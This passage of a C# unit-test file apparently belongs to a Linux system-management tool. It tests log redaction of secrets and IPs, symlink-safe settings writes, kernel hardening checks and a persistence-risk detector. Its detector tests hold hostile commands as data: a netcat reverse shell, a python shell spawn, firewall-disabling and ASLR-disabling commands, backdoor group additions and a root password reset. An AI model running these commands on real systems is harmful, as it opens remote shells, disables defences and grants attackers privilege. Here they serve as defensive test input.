        Assert.Equal(clean, LinuxTelemetryHelper.SanitizeLinuxLogs(clean));
        Assert.DoesNotContain("xaSec11", clean);
        Assert.DoesNotContain("stSec22", clean);
        Assert.DoesNotContain("idSec33", clean);
        Assert.DoesNotContain("csSec44", clean);
        Assert.DoesNotContain("pxSec55", clean);
        Assert.DoesNotContain("smSec66", clean);
        Assert.DoesNotContain("dbSec77", clean);
        Assert.Contains("proxy_password=[REDACTED]", clean);
        Assert.Contains("db_password=[REDACTED]", clean);

        var (suidOk, suidStatus) = LinuxTelemetryHelper.EvaluateKernelSuidDumpable("0\n");
        Assert.True(suidOk);
        Assert.Contains("Disabled", suidStatus);

        var (suidBad, suidBadStatus) = LinuxTelemetryHelper.EvaluateKernelSuidDumpable("2");
        Assert.False(suidBad);
        Assert.Contains("Allowed", suidBadStatus);

        Assert.Equal("#FF2A85", LinuxTelemetryHelper.SanitizeAccentHex(" #ff2a85 "));
        Assert.Equal("#00E5FF", LinuxTelemetryHelper.SanitizeAccentHex("invalid-color"));
    }

    [Fact]
    public void Cycle377_RedactsNonnumericPortXsrfZoneIpv6_AndBlocksSymlinkSettingsWrites()
    {
        string raw =
            "InvalidURL: nonnumeric port: 'alice:SuperPass99@198.51.100.42' " +
            "x-csrf-token: xcs11 csrftoken=dj22 X-XSRF-Token: ax33 " +
            "peer=[2001:4860:4860::8888%eth0] loop=[::1%lo]";
        string clean = LinuxTelemetryHelper.SanitizeLinuxLogs(raw);
        Assert.Equal(clean, LinuxTelemetryHelper.SanitizeLinuxLogs(clean));
        Assert.DoesNotContain("alice", clean);
        Assert.DoesNotContain("SuperPass99", clean);
        Assert.DoesNotContain("xcs11", clean);
        Assert.DoesNotContain("dj22", clean);
        Assert.DoesNotContain("ax33", clean);
        Assert.DoesNotContain("2001:4860:4860::8888", clean);
        Assert.Contains("[REDACTED-IP]", clean);
        Assert.Contains("[::1%lo]", clean);

        Assert.True(LinuxTelemetryHelper.HasSymlinkOrReparseInPath("/tmp/bad\nfile.json"));

        string tempDir = Path.Combine(Path.GetTempPath(), $"pcman_linux_c377_{Guid.NewGuid():N}");
        string realDir = Path.Combine(tempDir, "real_cfg");
        string linkDir = Path.Combine(tempDir, "link_cfg");
        Directory.CreateDirectory(realDir);
        string realSettings = Path.Combine(realDir, "settings.json");
        string linkSettings = Path.Combine(linkDir, "settings.json");
        try
        {
            File.WriteAllText(realSettings, "{\"keep\":true}");
            if (OperatingSystem.IsWindows())
            {
                using var p = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo
                {
                    FileName = "cmd.exe",
                    Arguments = $"/c mklink /J \"{linkDir}\" \"{realDir}\"",
                    CreateNoWindow = true,
                    UseShellExecute = false
                });
                p!.WaitForExit(5000);
                Assert.Equal(0, p.ExitCode);
            }
            else
            {
                Directory.CreateSymbolicLink(linkDir, realDir);
            }

            Assert.True(LinuxTelemetryHelper.HasSymlinkOrReparseInPath(linkSettings));
            var svc = new PCMan.Linux.Services.LinuxSystemService(linkSettings);
            svc.SaveSettings(new PCMan.Linux.Models.LinuxSettings(CpuCapPercent: 75, AutoCoolTempC: 70, ThemeAccentHex: "#FF2A85"));
            Assert.Equal("{\"keep\":true}", File.ReadAllText(realSettings));
        }
        finally
        {
            if (Directory.Exists(linkDir)) Directory.Delete(linkDir, recursive: false);
            if (Directory.Exists(tempDir)) Directory.Delete(tempDir, recursive: true);
        }
    }

    [Fact]
    public void SanitizeLinuxLogs_ApiKey_ZoneIpv6_And_SettingsLoad_Cycle401()
    {
        const string raw =
            "Authorization: ApiKey Secret~Key_987654 " +
            "Proxy-Authorization: Api-Key Proxy~Secret_1234 " +
            "standalone ApiKey standalone~Key12345 " +
            "X-XSRF-Token: xsrf_abc99 " +
            "remote=2001:4860:4860::8888%eth0 mapped=::ffff:203.0.113.5%eth0 local=fe80::1%eth0";

        string once = LinuxTelemetryHelper.SanitizeLinuxLogs(raw, maxLines: 0);
        string twice = LinuxTelemetryHelper.SanitizeLinuxLogs(once, maxLines: 0);
        Assert.Equal(once, twice);
        Assert.DoesNotContain("Secret~Key_987654", once);
        Assert.DoesNotContain("Proxy~Secret_1234", once);
        Assert.DoesNotContain("standalone~Key12345", once);
        Assert.DoesNotContain("xsrf_abc99", once);
        Assert.DoesNotContain("2001:4860:4860::8888", once);
        Assert.DoesNotContain("203.0.113.5", once);
        Assert.DoesNotContain("[REDACTED-IP]%eth0", once);
        Assert.Contains("fe80::1%eth0", once);

        string tempDir = Path.Combine(Path.GetTempPath(), $"pcman_linux_c401_{Guid.NewGuid():N}");
        string realDir = Path.Combine(tempDir, "real_cfg");
        string linkDir = Path.Combine(tempDir, "link_cfg");
        Directory.CreateDirectory(realDir);
        string realSettings = Path.Combine(realDir, "settings.json");
        string linkSettings = Path.Combine(linkDir, "settings.json");
        File.WriteAllText(realSettings, "{\"CpuCapPercent\":55,\"AutoCoolTempC\":91,\"ThemeAccentHex\":\"#112233\"}");
        try
        {
            if (OperatingSystem.IsWindows())
            {
                using var p = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo
                {
                    FileName = "cmd.exe",
                    Arguments = $"/c mklink /J \"{linkDir}\" \"{realDir}\"",
                    CreateNoWindow = true,
                    UseShellExecute = false
                });
                p!.WaitForExit(5000);
                Assert.Equal(0, p.ExitCode);
            }
            else
            {
                Directory.CreateSymbolicLink(linkDir, realDir);
            }

            var svc = new PCMan.Linux.Services.LinuxSystemService(linkSettings);
            var loaded = svc.LoadSettings();
            Assert.NotEqual(55, loaded.CpuCapPercent);
            Assert.NotEqual("#112233", loaded.ThemeAccentHex);
            svc.SaveSettings(new PCMan.Linux.Models.LinuxSettings(CpuCapPercent: 80, AutoCoolTempC: 72, ThemeAccentHex: "#FF2A85"));
            Assert.Contains("\"CpuCapPercent\":55", File.ReadAllText(realSettings));
        }
        finally
        {
            if (Directory.Exists(linkDir)) Directory.Delete(linkDir, recursive: false);
            if (Directory.Exists(tempDir)) Directory.Delete(tempDir, recursive: true);
        }
    }

    [Fact]
    public async Task SanitizeLogs_ApiKeyGuard_FailClosedSymlink_BoundedRead_And_AtomicWrite_Cycle425()
    {
        const string sample =
            "token=ApiKey Secret~Key_1234 " +
            "hdr=Api-Key Proxy~Secret_99, " +
            "standalone ApiKey standAlone~Key123 " +
            "--api-key=cliSecret99, " +
            "-api-key singleHyphen99 " +
            "note=the apikey is missing";

        string once = LinuxTelemetryHelper.SanitizeLinuxLogs(sample, maxLines: 0);
        Assert.Equal(once, LinuxTelemetryHelper.SanitizeLinuxLogs(once, maxLines: 0));
        Assert.DoesNotContain("Secret~Key_1234", once);
        Assert.DoesNotContain("Proxy~Secret_99", once);
        Assert.DoesNotContain("standAlone~Key123", once);
        Assert.DoesNotContain("cliSecret99", once);
        Assert.DoesNotContain("singleHyphen99", once);
        Assert.Contains("token=ApiKey [REDACTED]", once);
        Assert.Contains("--api-key [REDACTED],", once);
        Assert.Contains("-api-key [REDACTED]", once);
        Assert.Contains("the apikey is missing", once);

        Assert.True(LinuxTelemetryHelper.HasSymlinkOrReparseInPath(null));
        Assert.True(LinuxTelemetryHelper.HasSymlinkOrReparseInPath(string.Empty));
        Assert.True(LinuxTelemetryHelper.HasSymlinkOrReparseInPath("   "));
        Assert.True(LinuxTelemetryHelper.HasSymlinkOrReparseInPath("/tmp/bad\x01file.json"));

        string tempDir = Path.Combine(Path.GetTempPath(), $"pcman_linux_c425_{Guid.NewGuid():N}");
        string realDir = Path.Combine(tempDir, "real_cfg");
        string linkDir = Path.Combine(tempDir, "link_cfg");
        Directory.CreateDirectory(realDir);
        try
        {
            string nestedSync = Path.Combine(tempDir, "nested", "sync.txt");
            LinuxTelemetryHelper.WriteAtomicUtf8Text(nestedSync, "hello sync");
            Assert.Equal("hello sync", LinuxTelemetryHelper.ReadSafeTextFile(nestedSync, maxBytes: 64));
            Assert.Throws<InvalidDataException>(() => LinuxTelemetryHelper.ReadSafeTextFile(nestedSync, maxBytes: 4));

            string nestedAsync = Path.Combine(tempDir, "nested", "async.md");
            await LinuxTelemetryHelper.WriteAtomicUtf8TextAsync(nestedAsync, "hello async report");
            Assert.Equal("hello async report", LinuxTelemetryHelper.ReadSafeTextFile(nestedAsync, maxBytes: 64));
            Assert.Equal("hello as", LinuxTelemetryHelper.ReadSharedTextSafe(nestedAsync, maxBytes: 8));

            string bigSettings = Path.Combine(tempDir, "oversized_settings.json");
            File.WriteAllText(bigSettings, "{\"CpuCapPercent\":55,\"Pad\":\"" + new string('x', (1024 * 1024) + 64) + "\"}");
            Assert.Throws<InvalidDataException>(() => LinuxTelemetryHelper.ReadSafeTextFile(bigSettings, maxBytes: 1024 * 1024));
            var svc = new PCMan.Linux.Services.LinuxSystemService(bigSettings);
            var fallback = svc.LoadSettings();
            Assert.Equal(85, fallback.CpuCapPercent);

            if (OperatingSystem.IsWindows())
            {
                using var p = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo
                {
                    FileName = "cmd.exe",
                    Arguments = $"/c mklink /J \"{linkDir}\" \"{realDir}\"",
                    CreateNoWindow = true,
                    UseShellExecute = false
                });
                p!.WaitForExit(5000);
                Assert.Equal(0, p.ExitCode);
            }
            else
            {
                Directory.CreateSymbolicLink(linkDir, realDir);
            }

            string symlinkTarget = Path.Combine(linkDir, "blocked.txt");
            Assert.Throws<UnauthorizedAccessException>(() => LinuxTelemetryHelper.WriteAtomicUtf8Text(symlinkTarget, "blocked"));
            await Assert.ThrowsAsync<UnauthorizedAccessException>(() => LinuxTelemetryHelper.WriteAtomicUtf8TextAsync(symlinkTarget, "blocked"));
        }
        finally
        {
            if (Directory.Exists(linkDir)) Directory.Delete(linkDir, recursive: false);
            if (Directory.Exists(tempDir)) Directory.Delete(tempDir, recursive: true);
        }
    }

    [Fact]
    public void SanitizeLogs_HyphenBearerProse_ToctouReadSafe_And_ModernLinuxPersistence_Cycle456()
    {
        const string sample =
            "node[foo-Bearer tokNode88] " +
            "[203.0.113.55-Bearer tokSecret77] " +
            "--api-key=cliSec99, " +
            "-token singleHyphen99 " +
            "non-bearer header non-bearer check-up non-secret value non-secret=keepme post-token summary";

        string once = LinuxTelemetryHelper.SanitizeLinuxLogs(sample, maxLines: 0);
        Assert.Equal(once, LinuxTelemetryHelper.SanitizeLinuxLogs(once, maxLines: 0));
        Assert.DoesNotContain("tokNode88", once);
        Assert.DoesNotContain("tokSecret77", once);
        Assert.DoesNotContain("cliSec99", once);
        Assert.DoesNotContain("singleHyphen99", once);
        Assert.DoesNotContain("203.0.113.55", once);
        Assert.Contains("node[foo-Bearer [REDACTED]]", once);
        Assert.Contains("[[REDACTED-IP]-Bearer [REDACTED]]", once);
        Assert.Contains("--api-key [REDACTED],", once);
        Assert.Contains("-token [REDACTED]", once);
        Assert.Contains("non-bearer header", once);
        Assert.Contains("non-bearer check-up", once);
        Assert.Contains("non-secret value", once);
        Assert.Contains("non-secret=keepme", once);
        Assert.Contains("post-token summary", once);

        var (nftOk, nftStatus) = LinuxTelemetryHelper.EvaluateLinuxPersistenceRisks("ExecStart=/usr/sbin/nft flush ruleset");
        Assert.False(nftOk);
        Assert.Contains("defense-tamper", nftStatus);

        var (privOk, privStatus) = LinuxTelemetryHelper.EvaluateLinuxPersistenceRisks("@reboot root usermod -aG sudo backdooruser");
        Assert.False(privOk);
        Assert.Contains("privilege-backdoor", privStatus);
    }

    [Fact]
    public void SanitizeLogs_QueryAmpAuthHyphen_Aslr_And_PersistenceRules_Cycle523()
    {
        // 1. URL query secret scrubbing preserves '&next=...' while redacting auth= and compound hyphenated secrets, keeping non-auth=keep
        const string sample =
            "https://example.org/cb?token=secVal99&next=dashboard&non-auth=keep&auth=RealAuth77 " +
            "app-token=HyphenTok88 helper-203.0.113.77-token=secretVal99.sh " +
            "Bearer tokBearer99&keep=1 --api-key cliSec99&stay=1";
        string cleaned = LinuxTelemetryHelper.SanitizeLinuxLogs(sample, maxLines: 0);
        Assert.DoesNotContain("secVal99", cleaned);
        Assert.DoesNotContain("RealAuth77", cleaned);
        Assert.DoesNotContain("HyphenTok88", cleaned);
        Assert.DoesNotContain("secretVal99", cleaned);
        Assert.DoesNotContain("tokBearer99", cleaned);
        Assert.DoesNotContain("cliSec99", cleaned);
        Assert.DoesNotContain("203.0.113.77", cleaned);
        Assert.Contains("token=[REDACTED]&next=dashboard&non-auth=keep&auth=[REDACTED]", cleaned);
        Assert.Contains("app-token=[REDACTED]", cleaned);
        Assert.Contains("helper-[REDACTED-IP]-token=[REDACTED]", cleaned);
        Assert.Contains("Bearer [REDACTED]&keep=1", cleaned);
        Assert.Contains("--api-key [REDACTED]&stay=1", cleaned);

        // 2. ASLR hardening check (/proc/sys/kernel/randomize_va_space)
        var (aslrOk, aslrMsg) = LinuxTelemetryHelper.EvaluateKernelAslr("2");
        Assert.True(aslrOk);
        Assert.Contains("Full ASLR", aslrMsg);
        var (aslrBad, _) = LinuxTelemetryHelper.EvaluateKernelAslr("0");
        Assert.False(aslrBad);

        // 3. Expanded Linux reverse-shell, python cradle, firewall/ASLR tamper, and backdoor privilege rules
        foreach (string cmd in new[]
        {
            "mkfifo /tmp/f; cat /tmp/f | /bin/sh -i | nc 203.0.113.5 4444 > /tmp/f",
            "python3 -c 'import subprocess,os; subprocess.call([\"/bin/sh\"])'",
            "ExecStart=/usr/sbin/iptables -P INPUT ACCEPT",
            "ExecStart=/usr/bin/systemctl mask firewalld",
            "echo 0 > /proc/sys/kernel/randomize_va_space",
            "@reboot root gpasswd -a baduser wheel",
            "echo 'root:pwn' | chpasswd",
        })
        {
            var (ok, status) = LinuxTelemetryHelper.EvaluateLinuxPersistenceRisks(cmd);
            Assert.False(ok);
            Assert.Contains("HIGH", status);
        }
    }

    [Fact]
    public void P1_P2_OstreeHomeLink_SteamLibraryVdf_UfwConf_AndProtectedDesktopProcesses_WorkCleanly()
    {
        // P1-4: ostree /home -> /var/home allowed on Linux only; non-home or Windows symlinks blocked
        Assert.True(LinuxTelemetryHelper.IsAllowedOstreeHomeLink("/home", "var/home", isLinux: true));
        Assert.True(LinuxTelemetryHelper.IsAllowedOstreeHomeLink("/home", "/var/home", isLinux: true));
        Assert.False(LinuxTelemetryHelper.IsAllowedOstreeHomeLink("/home/user", "/tmp/evil", isLinux: true));
        Assert.False(LinuxTelemetryHelper.IsAllowedOstreeHomeLink("/home", "/var/home", isLinux: false));

        // P1-4: libraryfolders.vdf secondary SSD / microSD discovery
        const string sampleVdf = """
            "libraryfolders"
            {
                "0" { "path" "/home/deck/.local/share/Steam" }
                "1" { "path" "/run/media/mmcblk0p1/SteamLibrary" }
            }
            """;
        var libs = LinuxTelemetryHelper.ParseSteamLibraryPaths(sampleVdf);
        Assert.Equal(2, libs.Count);
        Assert.Contains("/run/media/mmcblk0p1/SteamLibrary", libs);

        // P1-1: ufw.conf non-root check
        Assert.True(LinuxTelemetryHelper.ParseUfwEnabledFromConf("# comment\nENABLED=yes\n"));
        Assert.False(LinuxTelemetryHelper.ParseUfwEnabledFromConf("ENABLED=no\n"));

        // P2-2 & P2-3 & P2-4: irq/softirq/steal jiffies, pseudo-mount filtering, desktop process protection
        long pIdle = 0, pTotal = 0;
        double load = LinuxTelemetryHelper.ParseProcStatCpuLoad("cpu  1000 0 200 8000 0 300 200 300", ref pIdle, ref pTotal);
        Assert.Equal(20.0, load); // 2000 active / 10000 total
        Assert.True(LinuxTelemetryHelper.ShouldSkipMountPoint("/proc/sys"));
        Assert.True(LinuxTelemetryHelper.ShouldSkipMountPoint("/run/user/1000"));
        Assert.True(LinuxTelemetryHelper.IsProtectedProcess(4500, 9999, "gnome-shell"));
        Assert.True(LinuxTelemetryHelper.IsProtectedProcess(4501, 9999, "kwin_wayland"));
        Assert.False(LinuxTelemetryHelper.IsProtectedProcess(4502, 9999, "stress-ng"));
    }
}
